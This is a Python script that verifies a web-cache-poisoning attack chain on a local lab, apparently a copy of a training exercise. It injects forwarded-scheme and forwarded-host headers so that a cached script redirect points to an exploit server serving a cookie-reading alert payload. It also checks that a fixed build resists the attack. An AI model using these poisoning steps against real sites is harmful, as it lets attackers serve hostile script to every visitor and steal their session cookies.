#!/usr/bin/env python3
"""Verify the web-cache-poisoning chain on the local lab without a browser.

Steps (mirrors the official solution):
  1. tracking.js is cacheable (X-Cache: miss → hit on resend)
  2. X-Forwarded-Scheme: nothttps → 302 to https:// same URL
  3. + X-Forwarded-Host: example.com → Location attacker-controlled
  4. poison the CLEAN url pointing at the local exploit server
  5. a CLEAN request (no headers) to the same URL → X-Cache: hit, poisoned 302
  6. exploit server serves alert(document.cookie) over https
  7. the FIXED build (3201) ignores the headers and Varys the cache
"""
import ssl
import urllib.request

import aiohttp

HOST = "academy.lvh.me:3200"
CLEAN = "http://127.0.0.1:3200/resources/js/tracking.js"
EXPLOIT = "https://localhost:9444/resources/js/tracking.js"
SECURE = "http://127.0.0.1:3201/resources/js/tracking.js"


def fetch(url, headers=None):
    async def go():
        async with aiohttp.ClientSession() as s:
            async with s.get(url, headers=headers or {}, allow_redirects=False) as r:
                return r.status, dict(r.headers), await r.text()
    import asyncio
    return asyncio.run(go())


def fetch_ssl(url):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with urllib.request.urlopen(url, context=ctx, timeout=10) as r:
        return r.status, r.read().decode()


async def main():
    async with aiohttp.ClientSession() as s:
        # reset cache
        async with s.get("http://127.0.0.1:3200/reset", headers={"Host": "academy.lvh.me:3200"}) as r:
            pass

        # 1) cacheable (probe with a cache-buster so we don't seed the CLEAN key)
        async with s.get(CLEAN + "?cb=0", headers={"Host": HOST}, allow_redirects=False) as r:
            print("tracking.js initial :", r.status, "X-Cache:", r.headers.get("X-Cache"))

        # 2) XFS alone
        async with s.get(CLEAN + "?cb=1", headers={"Host": HOST, "X-Forwarded-Scheme": "nothttps"}, allow_redirects=False) as r:
            print("XFS only             :", r.status, "Location:", r.headers.get("Location"))

        # 3) XFS + XFH
        async with s.get(CLEAN + "?cb=2", headers={"Host": HOST, "X-Forwarded-Scheme": "nothttps", "X-Forwarded-Host": "example.com"}, allow_redirects=False) as r:
            print("XFS+XFH              :", r.status, "Location:", r.headers.get("Location"))

        # 4) poison the CLEAN url (must win the race while key is empty, like the real lab)
        async with s.get(CLEAN, headers={"Host": HOST, "X-Forwarded-Scheme": "nothttps", "X-Forwarded-Host": "localhost:9444"}, allow_redirects=False) as r:
            print("poison clean url     :", r.status, "Location:", r.headers.get("Location"), "X-Cache:", r.headers.get("X-Cache"))

        # 5) clean request → poisoned cache hit
        async with s.get(CLEAN, headers={"Host": HOST}, allow_redirects=False) as r:
            print("clean request (hit)  :", r.status, "Location:", r.headers.get("Location"), "X-Cache:", r.headers.get("X-Cache"))

        # secure variant
        async with s.get(SECURE, headers={"Host": "academy.lvh.me:3201", "X-Forwarded-Scheme": "nothttps", "X-Forwarded-Host": "localhost:9444"}, allow_redirects=False) as r:
            print("secure poison try    :", r.status, "Vary:", r.headers.get("Vary"))
        async with s.get(SECURE, headers={"Host": "academy.lvh.me:3201"}, allow_redirects=False) as r:
            print("secure clean request :", r.status, "Vary:", r.headers.get("Vary"))

    st, body = fetch_ssl(EXPLOIT)
    print("exploit server https  :", st, "body:", body)


if __name__ == "__main__":
    asyncio = __import__("asyncio")
    asyncio.run(main())